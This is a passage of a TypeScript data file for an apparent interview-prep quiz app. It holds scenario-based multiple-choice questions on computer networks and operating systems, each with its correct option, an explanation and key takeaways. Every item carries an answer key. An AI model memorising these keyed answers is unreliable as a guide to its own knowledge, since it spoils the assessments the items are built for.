// Technical MCQs Data (Scenario & Application Based)
// Covering Computer Networks, Operating Systems, Java, Python, OOPS, AI, Machine Learning, Cloud Computing, Cyber Security, Pseudocode, SQL & DBMS, MS Office & Excel

export type MCQTopic =
  | 'Computer Networks'
  | 'Operating Systems'
  | 'Java'
  | 'Python'
  | 'OOPS'
  | 'Artificial Intelligence'
  | 'Machine Learning'
  | 'Cloud Computing'
  | 'Cyber Security'
  | 'Pseudocode'
  | 'SQL & DBMS'
  | 'MS Office & Excel';

export interface MCQOption {
  id: string; // 'A' | 'B' | 'C' | 'D'
  text: string;
}

export interface TechnicalMCQ {
  id: number;
  topic: MCQTopic;
  subtopic: string;
  difficulty: 'Beginner' | 'Intermediate' | 'Advanced';
  scenario: string;
  question: string;
  options: MCQOption[];
  correctOption: string;
  explanation: string;
  keyTakeaway: string;
  companies: string[];
  tags: string[];
}

export interface MCQTopicMeta {
  id: string;
  name: MCQTopic;
  description: string;
  badgeColor: string;
  icon: string;
}

export const MCQ_TOPICS_META: MCQTopicMeta[] = [
  {
    "id": "cn",
    "name": "Computer Networks",
    "description": "Protocols, TCP/UDP transport mechanics, routing, DNS, latency, HTTP/2/3, and network troubleshooting.",
    "badgeColor": "bg-blue-100 text-blue-700 dark:bg-blue-950 dark:text-blue-300 border-blue-200 dark:border-blue-800",
    "icon": "Network"
  },
  {
    "id": "os",
    "name": "Operating Systems",
    "description": "Concurrency, scheduling, deadlock detection, memory management, page replacement, and system calls.",
    "badgeColor": "bg-indigo-100 text-indigo-700 dark:bg-indigo-950 dark:text-indigo-300 border-indigo-200 dark:border-indigo-800",
    "icon": "Cpu"
  },
  {
    "id": "java",
    "name": "Java",
    "description": "JVM memory model, collections, garbage collection, multithreading, stream pipelines, and exception handling.",
    "badgeColor": "bg-amber-100 text-amber-700 dark:bg-amber-950 dark:text-amber-300 border-amber-200 dark:border-amber-800",
    "icon": "Coffee"
  },
  {
    "id": "python",
    "name": "Python",
    "description": "GIL execution, memory references, decorators, generators, asynchronous I/O, and data structure internals.",
    "badgeColor": "bg-emerald-100 text-emerald-700 dark:bg-emerald-950 dark:text-emerald-300 border-emerald-200 dark:border-emerald-800",
    "icon": "Terminal"
  },
  {
    "id": "oops",
    "name": "OOPS",
    "description": "Design patterns, SOLID principles, polymorphism dispatch, composition vs inheritance, and class modeling.",
    "badgeColor": "bg-purple-100 text-purple-700 dark:bg-purple-950 dark:text-purple-300 border-purple-200 dark:border-purple-800",
    "icon": "Layers"
  },
  {
    "id": "ai",
    "name": "Artificial Intelligence",
    "description": "Heuristic search, A* algorithm, Alpha-Beta pruning, CSP backtracking, and state-space planning.",
    "badgeColor": "bg-cyan-100 text-cyan-700 dark:bg-cyan-950 dark:text-cyan-300 border-cyan-200 dark:border-cyan-800",
    "icon": "Brain"
  },
  {
    "id": "ml",
    "name": "Machine Learning",
    "description": "Loss functions, bias-variance tradeoff, metric selection under imbalance, regularization, and overfitting prevention.",
    "badgeColor": "bg-rose-100 text-rose-700 dark:bg-rose-950 dark:text-rose-300 border-rose-200 dark:border-rose-800",
    "icon": "BarChart3"
  },
  {
    "id": "cloud",
    "name": "Cloud Computing",
    "description": "Serverless architectures, elasticity, circuit breakers, caching tiers, high availability, and RTO/RPO disaster recovery.",
    "badgeColor": "bg-sky-100 text-sky-700 dark:bg-sky-950 dark:text-sky-300 border-sky-200 dark:border-sky-800",
    "icon": "Cloud"
  },
  {
    "id": "security",
    "name": "Cyber Security",
    "description": "SQL injection, XSS defense, CSRF mitigation, token vulnerabilities, cryptographic hashing, and Zero Trust access.",
    "badgeColor": "bg-red-100 text-red-700 dark:bg-red-950 dark:text-red-300 border-red-200 dark:border-red-800",
    "icon": "ShieldAlert"
  },
  {
    "id": "pseudocode",
    "name": "Pseudocode",
    "description": "Bitwise operations (&, |, ^, <<, >>), output tracing, nested loops, recursion trees, and short-circuit logic.",
    "badgeColor": "bg-violet-100 text-violet-700 dark:bg-violet-950 dark:text-violet-300 border-violet-200 dark:border-violet-800",
    "icon": "FileCode2"
  },
  {
    "id": "sql",
    "name": "SQL & DBMS",
    "description": "Joins, GROUP BY/HAVING, ACID transactions, normalization (1NF-BCNF), clustered indexing, and constraints.",
    "badgeColor": "bg-teal-100 text-teal-700 dark:bg-teal-950 dark:text-teal-300 border-teal-200 dark:border-teal-800",
    "icon": "Database"
  },
  {
    "id": "msoffice",
    "name": "MS Office & Excel",
    "description": "VLOOKUP/XLOOKUP, Pivot Tables, $A$1 absolute references, conditional formatting, error codes, and shortcuts.",
    "badgeColor": "bg-emerald-100 text-emerald-700 dark:bg-emerald-950 dark:text-emerald-300 border-emerald-200 dark:border-emerald-800",
    "icon": "Sheet"
  }
];

export const TECHNICAL_MCQS: TechnicalMCQ[] = [
  {
    "id": 1,
    "topic": "Computer Networks",
    "subtopic": "Transport Layer Protocols",
    "difficulty": "Intermediate",
    "scenario": "A financial brokerage is building a real-time live stock ticker that broadcasts market price updates every 10 milliseconds to 50,000 active traders. Occasional dropped packets are acceptable because the next quote will overwrite the previous one, but latency must remain under 15ms without retransmission delays.",
    "question": "Which transport protocol and delivery strategy is most suitable for this live ticker application?",
    "options": [
      {
        "id": "A",
        "text": "TCP with Nagle's algorithm enabled to maximize throughput efficiency."
      },
      {
        "id": "B",
        "text": "UDP Multicast with lightweight sequence numbers for ordering."
      },
      {
        "id": "C",
        "text": "Standard TCP with large receive window buffers to prevent congestion."
      },
      {
        "id": "D",
        "text": "HTTP/1.1 persistent polling with Keep-Alive headers."
      }
    ],
    "correctOption": "B",
    "explanation": "UDP Multicast avoids head-of-line blocking and eliminates retransmission delays (ACK/NACK round-trips). For live ticker quotes, freshness matters more than reliability because a dropped price update is immediately superseded by the next tick 10ms later. Nagle's algorithm (Option A) actually batches small packets causing latency spikes.",
    "keyTakeaway": "In low-latency streaming where newer data obsoletes older data, UDP without retransmission overhead is preferred over TCP.",
    "companies": [
      "Amazon",
      "Google",
      "Goldman Sachs",
      "Morgan Stanley"
    ],
    "tags": [
      "tcp-udp",
      "latency",
      "real-time",
      "streaming"
    ]
  },
  {
    "id": 2,
    "topic": "Computer Networks",
    "subtopic": "Network Security & TCP Handshake",
    "difficulty": "Advanced",
    "scenario": "During a flash-sale event, an e-commerce platform's load balancer is swamped with thousands of spoofed TCP SYN packets with unreachable source IPs. The server's TCP half-open connection backlog table is completely exhausted, causing legitimate users to experience connection timeouts.",
    "question": "Which kernel-level mechanism should the system engineers enable to mitigate this SYN Flood attack without allocating memory in the backlog table?",
    "options": [
      {
        "id": "A",
        "text": "Increase the TCP receive buffer size (SO_RCVBUF) to 64MB."
      },
      {
        "id": "B",
        "text": "Enable TCP SYN Cookies (syncookies) in the Linux kernel configuration."
      },
      {
        "id": "C",
        "text": "Disable TCP Keep-Alive to terminate idle connections sooner."
      },
      {
        "id": "D",
        "text": "Switch the web server to HTTP pipelining mode."
      }
    ],
    "correctOption": "B",
    "explanation": "SYN Cookies encode the client connection state directly into the initial sequence number (ISN) of the SYN-ACK packet using cryptographic hashing. The server does not allocate a socket or memory in the backlog queue until the client returns the final ACK with the valid encoded sequence number, neutralizing memory exhaustion.",
    "keyTakeaway": "SYN Cookies prevent SYN Flood Denial-of-Service attacks by deferring connection memory allocation until the handshake completes.",
    "companies": [
      "Cloudflare",
      "Microsoft",
      "Amazon",
      "Cognizant"
    ],
    "tags": [
      "tcp-handshake",
      "syn-cookies",
      "dos-mitigation",
      "linux-kernel"
    ]
  },
  {
    "id": 3,
    "topic": "Computer Networks",
    "subtopic": "DNS & Latency Optimization",
    "difficulty": "Intermediate",
    "scenario": "An enterprise is planning to migrate its production database cluster to a new data center IP address next Tuesday at 2:00 AM. Currently, the domain record `api.company.com` has a DNS Time-To-Live (TTL) configured as 86,400 seconds (24 hours).",
    "question": "What is the correct operational procedure to ensure seamless traffic cutover without users connecting to the decommissioned IP for hours after migration?",
    "options": [
      {
        "id": "A",
        "text": "Flush DNS cache on the authoritative name server 5 minutes before the cutover."
      },
      {
        "id": "B",
        "text": "Lower the TTL of the record to 60 seconds at least 24 hours prior to the migration date."
      },
      {
        "id": "C",
        "text": "Add a CNAME record pointing to localhost on the old servers."
      },
      {
        "id": "D",
        "text": "Change the DNS record type from A to AAAA immediately at 2:00 AM."
      }
    ],
    "correctOption": "B",
    "explanation": "Because recursive DNS resolvers worldwide have cached the existing record for up to 24 hours (86,400s), any IP change would take up to 24 hours to propagate. By reducing the TTL to 60 seconds at least 24 hours in advance, all intermediate resolver caches expire the old record before the migration starts, ensuring rapid cutover.",
    "keyTakeaway": "Always reduce DNS TTL well in advance of scheduled IP migrations to ensure global resolver caches expire before cutover.",
    "companies": [
      "Google",
      "Amazon",
      "Accenture",
      "TCS"
    ],
    "tags": [
      "dns",
      "ttl",
      "migration",
      "caching"
    ]
  },
  {
    "id": 4,
    "topic": "Computer Networks",
    "subtopic": "IP Addressing & Subnetting",
    "difficulty": "Intermediate",
    "scenario": "A DevOps architect needs to configure an AWS VPC subnet for a Kubernetes worker node pool that will host 200 microservice pods. AWS reserves 5 IP addresses per subnet (network, router, DNS, future use, broadcast). The company policy mandates at least 25% spare IP capacity for auto-scaling.",
    "question": "Which smallest CIDR subnet block satisfies these requirements?",
    "options": [
      {
        "id": "A",
        "text": "10.0.1.0/25 (Total: 128 IPs)"
      },
      {
        "id": "B",
        "text": "10.0.1.0/24 (Total: 256 IPs)"
      },
      {
        "id": "C",
        "text": "10.0.1.0/23 (Total: 512 IPs)"
      },
      {
        "id": "D",
        "text": "10.0.1.0/26 (Total: 64 IPs)"
      }
    ],
    "correctOption": "B",
    "explanation": "200 pods + 25% spare capacity (50 pods) = 250 required IPs. Adding the 5 cloud-reserved IPs yields 255 IPs needed. A /24 subnet provides 2^(32-24) = 256 IPs (256 - 5 = 251 usable IPs in AWS). A /25 only provides 128 IPs, which is insufficient.",
    "keyTakeaway": "Calculate CIDR capacity using 2^(32-prefix) and account for cloud provider reserved addresses (typically 5 per subnet).",
    "companies": [
      "Amazon",
      "Microsoft",
      "Payoda",
      "Infosys"
    ],
    "tags": [
      "subnetting",
      "cidr",
      "cloud-networking",
      "kubernetes"
    ]
  },
  {
    "id": 5,
    "topic": "Computer Networks",
    "subtopic": "Application Layer Protocols (HTTP/2 vs HTTP/3)",
    "difficulty": "Advanced",
    "scenario": "A mobile banking app users in rural areas report severe UI freezing during screen transitions. Network telemetry indicates 8% packet loss over cellular connections. The app uses HTTP/2 over TLS 1.3.",
    "question": "Why does packet loss cause head-of-line blocking in HTTP/2, and how does HTTP/3 (QUIC) resolve it?",
    "options": [
      {
        "id": "A",
        "text": "HTTP/2 multiplexes streams over a single TCP connection, so one lost TCP segment stalls all streams until retransmitted; HTTP/3 uses UDP-based QUIC where streams are independent."
      },
      {
        "id": "B",
        "text": "HTTP/2 does not support header compression; HTTP/3 uses GZIP compression to reduce packet count."
      },
      {
        "id": "C",
        "text": "HTTP/2 requires 5 round-trips for TLS; HTTP/3 disables encryption on mobile networks."
      },
      {
        "id": "D",
        "text": "HTTP/2 limits streams to 10 concurrent requests; HTTP/3 allows infinite TCP sockets."
      }
    ],
    "correctOption": "A",
    "explanation": "HTTP/2 achieves application-layer multiplexing over a single underlying TCP connection. If an IP packet drops, TCP pauses delivery of all subsequent bytes across all multiplexed streams until the missing segment is retransmitted. HTTP/3 runs on QUIC (over UDP), providing stream-level flow control so only the affected stream waits.",
    "keyTakeaway": "HTTP/2 experiences TCP-level Head-Of-Line (HOL) blocking under packet loss. HTTP/3 solves this by migrating streams to QUIC over UDP.",
    "companies": [
      "Google",
      "Meta",
      "Uber",
      "Freshworks"
    ],
    "tags": [
      "http2",
      "http3",
      "quic",
      "head-of-line-blocking"
    ]
  },
  {
    "id": 6,
    "topic": "Computer Networks",
    "subtopic": "VPC & Routing Architecture",
    "difficulty": "Intermediate",
    "scenario": "A backend microservice running on an internal private subnet (without public IP addresses) needs to send credit card verification requests to an external payment provider over HTTPS. Company security policy strictly forbids incoming connections from the public internet.",
    "question": "Which architecture pattern enables outbound internet access while preventing unsolicited inbound traffic?",
    "options": [
      {
        "id": "A",
        "text": "Assign public Elastic IPs directly to the private subnet instances."
      },
      {
        "id": "B",
        "text": "Route outbound traffic through a NAT Gateway located in a public subnet with an Internet Gateway."
      },
      {
        "id": "C",
        "text": "Attach an Internet Gateway directly to the private subnet route table with 0.0.0.0/0."
      },
      {
        "id": "D",
        "text": "Create an open Security Group rule allowing all inbound TCP traffic on port 443."
      }
    ],
    "correctOption": "B",
    "explanation": "A NAT (Network Address Translation) Gateway located in a public subnet translates private IP addresses to its own public IP for outbound requests, tracking connection state. It allows outbound requests and their corresponding responses, but rejects any unsolicited inbound connections initiated from the outside world.",
    "keyTakeaway": "NAT Gateways provide outbound-only internet connectivity for private backend workloads, satisfying isolation compliance.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Capgemini",
      "Deloitte"
    ],
    "tags": [
      "nat-gateway",
      "vpc-routing",
      "security",
      "cloud"
    ]
  },
  {
    "id": 7,
    "topic": "Computer Networks",
    "subtopic": "TLS & Handshake Optimization",
    "difficulty": "Intermediate",
    "scenario": "A payments gateway API processes 50,000 HTTPS POST transactions per minute. Profiling reveals that CPU utilization is at 88% due to cryptographic asymmetric RSA/ECDHE handshakes initiated on every transaction.",
    "question": "Which HTTP and TLS feature should the client and server adopt to drastically reduce CPU overhead and handshake latency?",
    "options": [
      {
        "id": "A",
        "text": "HTTP Keep-Alive connection pooling combined with TLS Session Resumption (Session Tickets / 0-RTT in TLS 1.3)."
      },
      {
        "id": "B",
        "text": "Switch from HTTPS to HTTP with Base64 payload encoding."
      },
      {
        "id": "C",
        "text": "Increase the RSA private key size from 2048 bits to 8192 bits."
      },
      {
        "id": "D",
        "text": "Disable symmetric AES encryption and rely solely on Diffie-Hellman."
      }
    ],
    "correctOption": "A",
    "explanation": "Re-using existing TCP connections via HTTP Keep-Alive connection pools eliminates handshakes altogether for subsequent requests. When new connections must be established, TLS Session Resumption (via Session Tickets or TLS 1.3 0-RTT/1-RTT resumption) skips expensive asymmetric key generation, using pre-shared symmetric keys.",
    "keyTakeaway": "Connection reuse and TLS session resumption avoid full asymmetric handshakes, slashing server CPU usage and connection latency.",
    "companies": [
      "Stripe",
      "PayPal",
      "Amazon",
      "Payoda"
    ],
    "tags": [
      "tls",
      "https",
      "session-resumption",
      "optimization"
    ]
  },
  {
    "id": 8,
    "topic": "Computer Networks",
    "subtopic": "Load Balancing Algorithms",
    "difficulty": "Beginner",
    "scenario": "A modern stateless microservices web application is deployed across 10 identical backend instances behind an Application Load Balancer. All user authentication tokens are stateless JWTs carried in Authorization headers.",
    "question": "Which load balancing algorithm maximizes even server utilization without causing session stickiness bottlenecks?",
    "options": [
      {
        "id": "A",
        "text": "Source IP Affinity (Sticky Sessions)."
      },
      {
        "id": "B",
        "text": "Weighted Round-Robin or Least Outstanding Requests."
      },
      {
        "id": "C",
        "text": "Static DNS round-robin without health checks."
      },
      {
        "id": "D",
        "text": "Session Cookie pinning with 24-hour expiration."
      }
    ],
    "correctOption": "B",
    "explanation": "Because the architecture is stateless with JWT tokens, any server can handle any request. Least Outstanding Requests (or Weighted Round-Robin) routes incoming traffic dynamically to the instance currently doing the least work, avoiding uneven distribution caused by IP hashing or sticky sessions behind corporate NAT proxies.",
    "keyTakeaway": "Stateless services should avoid sticky sessions and use dynamic algorithms like Least Outstanding Requests for balanced load.",
    "companies": [
      "Amazon",
      "TCS",
      "Accenture",
      "Zoho"
    ],
    "tags": [
      "load-balancing",
      "round-robin",
      "stateless",
      "architecture"
    ]
  },
  {
    "id": 9,
    "topic": "Computer Networks",
    "subtopic": "MTU & Packet Fragmentation",
    "difficulty": "Advanced",
    "scenario": "Users connected via an IPsec corporate VPN report that pinging servers works fine, but file uploads and HTTPS web browsing repeatedly stall and time out. Wireshark captures show ICMP 'Destination Unreachable (Fragmentation Needed and DF set)' packets being dropped by intermediary routers.",
    "question": "What is the root cause of this failure and what is the proper network fix?",
    "options": [
      {
        "id": "A",
        "text": "VPN tunnel overhead exceeds the standard 1500-byte MTU, and Path MTU Discovery (PMTUD) black-holing is dropping packets with Don't Fragment (DF) set; resolve by configuring MSS clamping or lowering client MTU to ~1400."
      },
      {
        "id": "B",
        "text": "The VPN is using IPv4 instead of IPv6, which does not support packets larger than 512 bytes."
      },
      {
        "id": "C",
        "text": "TCP checksum offloading is corrupted by the router NIC."
      },
      {
        "id": "D",
        "text": "DNS query buffers are exceeding 53 bytes, causing DNS amplification."
      }
    ],
    "correctOption": "A",
    "explanation": "IPsec adds header encapsulation overhead (50-60 bytes). An application sending a standard 1500-byte packet with DF (Don't Fragment) bit set cannot fit into the 1500-byte physical MTU. If firewalls block ICMP Type 3 Code 4 (PMTUD Black Hole), the client never reduces packet size. Enabling TCP MSS Clamping on the router forces clients to negotiate smaller packet sizes.",
    "keyTakeaway": "Encapsulation tunnels (VPN, VXLAN, GRE) reduce available payload MTU; MSS Clamping prevents PMTUD black hole timeouts.",
    "companies": [
      "Cisco",
      "Juniper",
      "Microsoft",
      "IBM"
    ],
    "tags": [
      "mtu",
      "vpn",
      "packet-fragmentation",
      "pmtud"
    ]
  },
  {
    "id": 10,
    "topic": "Computer Networks",
    "subtopic": "TCP Congestion Control",
    "difficulty": "Intermediate",
    "scenario": "A live sports streaming platform notices that whenever 500,000 concurrent viewers join a match start simultaneously, video streams buffer in the first 3 seconds before stabilizing into HD 1080p quality.",
    "question": "Which phase of standard TCP congestion control causes this initial ramping delay?",
    "options": [
      {
        "id": "A",
        "text": "TCP Fast Retransmit."
      },
      {
        "id": "B",
        "text": "TCP Slow Start, where the Congestion Window (cwnd) starts at an initial small value and doubles exponentially per RTT."
      },
      {
        "id": "C",
        "text": "Selective Acknowledgment (SACK) negotiation."
      },
      {
        "id": "D",
        "text": "TCP FIN_WAIT_2 state timeout."
      }
    ],
    "correctOption": "B",
    "explanation": "TCP Slow Start prevents network overload by initializing the Congestion Window (cwnd) to a conservative value (e.g., 10 MSS) and doubling it each Round Trip Time until packet loss occurs or ssthresh is hit. Consequently, high-bitrate video streams must wait several RTT cycles to achieve full throughput.",
    "keyTakeaway": "TCP Slow Start exponentially probes network capacity, causing an initial ramp-up delay before reaching maximum bandwidth.",
    "companies": [
      "Netflix",
      "Amazon",
      "Google",
      "Hotstar"
    ],
    "tags": [
      "tcp-congestion",
      "slow-start",
      "bandwidth",
      "video-streaming"
    ]
  },
  {
    "id": 11,
    "topic": "Operating Systems",
    "subtopic": "Concurrency & Deadlocks",
    "difficulty": "Intermediate",
    "scenario": "A core banking microservice executes transfers between two accounts using mutex locks. Thread 1 transfers $100 from Account A to Account B (acquiring Lock A then Lock B). Concurrently, Thread 2 transfers $50 from Account B to Account A (acquiring Lock B then Lock A). Under high load, both threads hang indefinitely.",
    "question": "Which of Coffman's four deadlock conditions is directly broken by enforcing a strict global ordering on lock acquisition (e.g., always lock account with smaller ID first)?",
    "options": [
      {
        "id": "A",
        "text": "Mutual Exclusion"
      },
      {
        "id": "B",
        "text": "Hold and Wait"
      },
      {
        "id": "C",
        "text": "No Preemption"
      },
      {
        "id": "D",
        "text": "Circular Wait"
      }
    ],
    "correctOption": "D",
    "explanation": "If all threads acquire locks in the exact same predefined canonical order (e.g., Lock min(ID1, ID2) before max(ID1, ID2)), a circular dependency cycle cannot form in the Resource Allocation Graph. Eliminating the Circular Wait condition guarantees deadlock freedom.",
    "keyTakeaway": "Deadlocks can be prevented by breaking the Circular Wait condition via strict global lock acquisition ordering.",
    "companies": [
      "Amazon",
      "Google",
      "Microsoft",
      "Zoho"
    ],
    "tags": [
      "deadlock",
      "coffman-conditions",
      "concurrency",
      "mutex"
    ]
  },
  {
    "id": 12,
    "topic": "Operating Systems",
    "subtopic": "Thread Pools & Context Switching",
    "difficulty": "Intermediate",
    "scenario": "A software engineer configures a backend web server thread pool with 5,000 worker threads on a 4-core CPU server to handle 5,000 concurrent client requests. Under benchmark load, CPU utilization spikes to 100%, but request throughput plummets by 70%. Profiling shows CPU spending 65% of time inside `kernel_context_switch`.",
    "question": "Why did throughput decrease despite 100% CPU utilization, and what is the engineering remedy?",
    "options": [
      {
        "id": "A",
        "text": "Thrashing caused by CPU cache invalidation, register saving/restoring, and scheduling queue contention across 5,000 threads; remedy by using asynchronous non-blocking I/O (event loop) with thread pool size proportional to core count."
      },
      {
        "id": "B",
        "text": "The CPU ran out of clock cycles; remedy by overclocking the host machine."
      },
      {
        "id": "C",
        "text": "Linux kernel disabled preemption; remedy by switching to cooperative multitasking."
      },
      {
        "id": "D",
        "text": "Memory bus saturation due to swap memory usage."
      }
    ],
    "correctOption": "A",
    "explanation": "When thousands of threads compete on 4 CPU cores, the OS spends more cycles switching thread execution contexts (saving CPU registers, flushing TLB, reloading execution stack, scheduler overhead) than executing application code. Modern high-concurrency systems (Node.js, Netty, Go, Nginx) use event-driven I/O with small thread pools (~number of CPU cores).",
    "keyTakeaway": "Excessive threads cause catastrophic context-switching overhead. Asynchronous non-blocking event loops scale better on multi-core systems.",
    "companies": [
      "Microsoft",
      "Amazon",
      "Uber",
      "Cognizant"
    ],
    "tags": [
      "context-switch",
      "thread-pool",
      "multithreading",
      "performance"
    ]
  },
  {
    "id": 13,
    "topic": "Operating Systems",
    "subtopic": "Virtual Memory & Thrashing",
    "difficulty": "Advanced",
    "scenario": "A production Linux data-processing node running multiple memory-intensive analytics batch jobs suddenly becomes completely unresponsive to SSH commands. The disk I/O activity LED is continuously on at 100%, and memory metrics report 99% usage with high page-in / page-out rates.",
    "question": "What OS condition is taking place, and what is the underlying mechanism according to the Working Set Model?",
    "options": [
      {
        "id": "A",
        "text": "Disk fragmentation; the hard drive needs defragmenting."
      },
      {
        "id": "B",
        "text": "Thrashing; the sum of the working set sizes of all active processes exceeds available physical RAM, causing the OS to spend virtually all time swapping pages between disk and RAM."
      },
      {
        "id": "C",
        "text": "A hardware CPU interrupt storm caused by a broken network card."
      },
      {
        "id": "D",
        "text": "TLB cache corruption requiring a cold reboot."
      }
    ],
    "correctOption": "B",
    "explanation": "Thrashing occurs when total memory demanded by active processes (their working sets) exceeds physical RAM. The OS continuously evicts pages to disk swap and immediately page-faults to bring them back. As page faults surge, the CPU waits on disk I/O, triggering the scheduler to load more processes, exacerbating the collapse.",
    "keyTakeaway": "Thrashing happens when processes spend more time paging than executing because working set demand exceeds physical RAM.",
    "companies": [
      "Google",
      "Amazon",
      "Microsoft",
      "TCS"
    ],
    "tags": [
      "virtual-memory",
      "thrashing",
      "paging",
      "page-fault"
    ]
  },
  {
    "id": 14,
    "topic": "Operating Systems",
    "subtopic": "Process Lifecycle & Zombie Processes",
    "difficulty": "Intermediate",
    "scenario": "A microservice daemon spawns child worker processes using `fork()`. Over three weeks of continuous execution, the command `ps aux | grep 'Z'` shows thousands of entries with `[worker] <defunct>`. Eventually, the system refuses to create any new processes with error `EAGAIN: Resource temporarily unavailable`.",
    "question": "What is a zombie (<defunct>) process and how should the parent daemon be fixed?",
    "options": [
      {
        "id": "A",
        "text": "A process consuming 100% CPU; kill it using `kill -9`."
      },
      {
        "id": "B",
        "text": "A terminated child process whose exit status has not been read by its parent via `wait()` or `waitpid()`, holding an entry in the OS Process Table; parent must call `waitpid()` or handle SIGCHLD signal."
      },
      {
        "id": "C",
        "text": "A process that lost its parent and was adopted by init/systemd."
      },
      {
        "id": "D",
        "text": "A thread with a memory leak in its execution stack."
      }
    ],
    "correctOption": "B",
    "explanation": "When a child process terminates, the OS frees its memory and resources, but retains its exit code and Process ID (PID) in the Process Table so the parent can inspect its termination status. If the parent fails to call `wait()`/`waitpid()`, the PID remains occupied. Eventually, the system runs out of available PIDs (PID exhaustion).",
    "keyTakeaway": "Zombie processes occupy slots in the process table; parent processes must reap children using wait/waitpid or handle SIGCHLD.",
    "companies": [
      "Red Hat",
      "Amazon",
      "Oracle",
      "IBM"
    ],
    "tags": [
      "zombie-process",
      "fork-exec",
      "process-table",
      "signals"
    ]
  },
  {
    "id": 15,
    "topic": "Operating Systems",
    "subtopic": "Real-Time Scheduling & Priority Inversion",
    "difficulty": "Advanced",
    "scenario": "In Mars Pathfinder (1997), a real-time system had three tasks: High Priority (information bus), Medium Priority (communications), and Low Priority (meteorological sensor). Low acquired a mutex to write sensor data. Before releasing, Medium preempted Low. High then woke up and tried to acquire the mutex held by Low, but blocked. Because Medium had higher priority than Low, Medium kept running, preventing Low from releasing the mutex, starving High.",
    "question": "What classic OS scheduling defect occurred, and what protocol resolves it?",
    "options": [
      {
        "id": "A",
        "text": "Deadlock; resolved by Banker's Algorithm."
      },
      {
        "id": "B",
        "text": "Priority Inversion; resolved by Priority Inheritance Protocol (elevating Low's priority to High's priority while holding the mutex)."
      },
      {
        "id": "C",
        "text": "Race Condition; resolved by Peterson's Algorithm."
      },
      {
        "id": "D",
        "text": "Convoy Effect; resolved by Shortest Job First scheduling."
      }
    ],
    "correctOption": "B",
    "explanation": "Priority Inversion occurs when an intermediate-priority task prevents a low-priority task from releasing a shared resource required by a high-priority task. The solution is Priority Inheritance Protocol: whenever a high-priority task blocks on a resource held by a low-priority task, the low-priority task temporarily inherits the high priority until it releases the resource.",
    "keyTakeaway": "Priority Inheritance prevents intermediate tasks from preempting lock-holding low-priority tasks when high-priority tasks are waiting.",
    "companies": [
      "NASA",
      "Google",
      "Apple",
      "Lockheed Martin"
    ],
    "tags": [
      "priority-inversion",
      "real-time-os",
      "mutex",
      "priority-inheritance"
    ]
  },
  {
    "id": 16,
    "topic": "Operating Systems",
    "subtopic": "CPU Cache Hierarchy & Locality of Reference",
    "difficulty": "Beginner",
    "scenario": "A software engineer benchmarks two implementations of traversing a 10,000 x 10,000 two-dimensional array of integers in C/C++.\nLoop A iterates row-by-row: `arr[i][j]`.\nLoop B iterates column-by-column: `arr[j][i]`.\nBenchmark results reveal Loop A executes 12 times faster than Loop B.",
    "question": "What OS and computer architecture principle accounts for this massive performance difference?",
    "options": [
      {
        "id": "A",
        "text": "Loop A takes advantage of spatial locality because C arrays are stored in row-major order, allowing hardware prefetching into CPU L1/L2 cache lines; Loop B causes cache line misses on every access."
      },
      {
        "id": "B",
        "text": "The CPU ALU can only add numbers in horizontal coordinates."
      },
      {
        "id": "C",
        "text": "Loop B causes virtual memory page table lock contention."
      },
      {
        "id": "D",
        "text": "C compilers automatically unroll Loop A but refuse to unroll Loop B."
      }
    ],
    "correctOption": "A",
    "explanation": "C and C++ allocate multidimensional arrays in Row-Major order in contiguous memory. When `arr[i][0]` is loaded, the hardware prefetcher loads the next 64 bytes (the CPU cache line), bringing `arr[i][1..15]` into L1 cache for instant O(1) access. Column-by-column access jumps by 40,000 bytes per element, causing an L1/L2 cache miss on every access.",
    "keyTakeaway": "Memory access patterns matching physical data layout (spatial locality) maximize CPU L1/L2 cache line hits, multiplying performance.",
    "companies": [
      "Intel",
      "NVIDIA",
      "Amazon",
      "Microsoft"
    ],
    "tags": [
      "cache-locality",
      "cpu-cache",
      "spatial-locality",
      "performance"
    ]
  },
  {
    "id": 17,
    "topic": "Operating Systems",
    "subtopic": "Synchronization Primitives",
    "difficulty": "Intermediate",
    "scenario": "A multi-threaded document editor allows hundreds of reader threads to simultaneously inspect document content, while occasional writer threads make edits. Using a standard exclusive Mutex, reader throughput drops dramatically because readers serialize behind each other.",
    "question": "Which synchronization primitive allows concurrent read access while ensuring exclusive write access?",
    "options": [
      {
        "id": "A",
        "text": "Binary Semaphore"
      },
      {
        "id": "B",
        "text": "Reader-Writer Lock (Shared-Exclusive Lock)"
      },
      {
        "id": "C",
        "text": "Spinlock"
      },
      {
        "id": "D",
        "text": "Barrier"
      }
    ],
    "correctOption": "B",
    "explanation": "A Reader-Writer Lock (e.g., `pthread_rwlock_t` in POSIX or `ReentrantReadWriteLock` in Java) allows unlimited simultaneous readers (shared lock) when no writer is active. When a writer requests the lock, it obtains exclusive access, blocking all readers and other writers until modification completes.",
    "keyTakeaway": "Use Reader-Writer locks for read-heavy, write-infrequent shared state to eliminate reader serialization bottlenecks.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Zoho",
      "Accenture"
    ],
    "tags": [
      "reader-writer-lock",
      "concurrency",
      "synchronization",
      "mutex"
    ]
  },
  {
    "id": 18,
    "topic": "Operating Systems",
    "subtopic": "I/O Optimization & Zero-Copy",
    "difficulty": "Advanced",
    "scenario": "A high-performance file server reads static video files from disk and writes them to a network socket. Traditional implementation uses `read(file_fd, buf, len)` followed by `write(socket_fd, buf, len)`, requiring 4 context switches and 4 data copies between disk, kernel buffer, user space buffer, and socket buffer.",
    "question": "Which Linux system call enables 'Zero-Copy' data transfer directly between the disk page cache and the network interface card without passing through user space?",
    "options": [
      {
        "id": "A",
        "text": "`memcpy()`"
      },
      {
        "id": "B",
        "text": "`sendfile()` or `splice()`"
      },
      {
        "id": "C",
        "text": "`ioctl()`"
      },
      {
        "id": "D",
        "text": "`select()`"
      }
    ],
    "correctOption": "B",
    "explanation": "The `sendfile()` system call instructs the kernel to transfer data directly from page cache into network socket buffers via DMA (Direct Memory Access). This avoids copying data back-and-forth into user space memory buffers, cutting context switches in half and bypassing CPU memory bus saturation (used by Kafka, Nginx).",
    "keyTakeaway": "Zero-Copy via sendfile()/splice() streams data directly between kernel buffers via DMA, bypassing user-space copying.",
    "companies": [
      "Kafka (Apache)",
      "Netflix",
      "Google",
      "Amazon"
    ],
    "tags": [
      "zero-copy",
      "sendfile",
      "dma",
      "performance"
    ]
  },
  {
    "id": 19,
    "topic": "Operating Systems",
    "subtopic": "Disk Scheduling on Solid State Drives",
    "difficulty": "Intermediate",
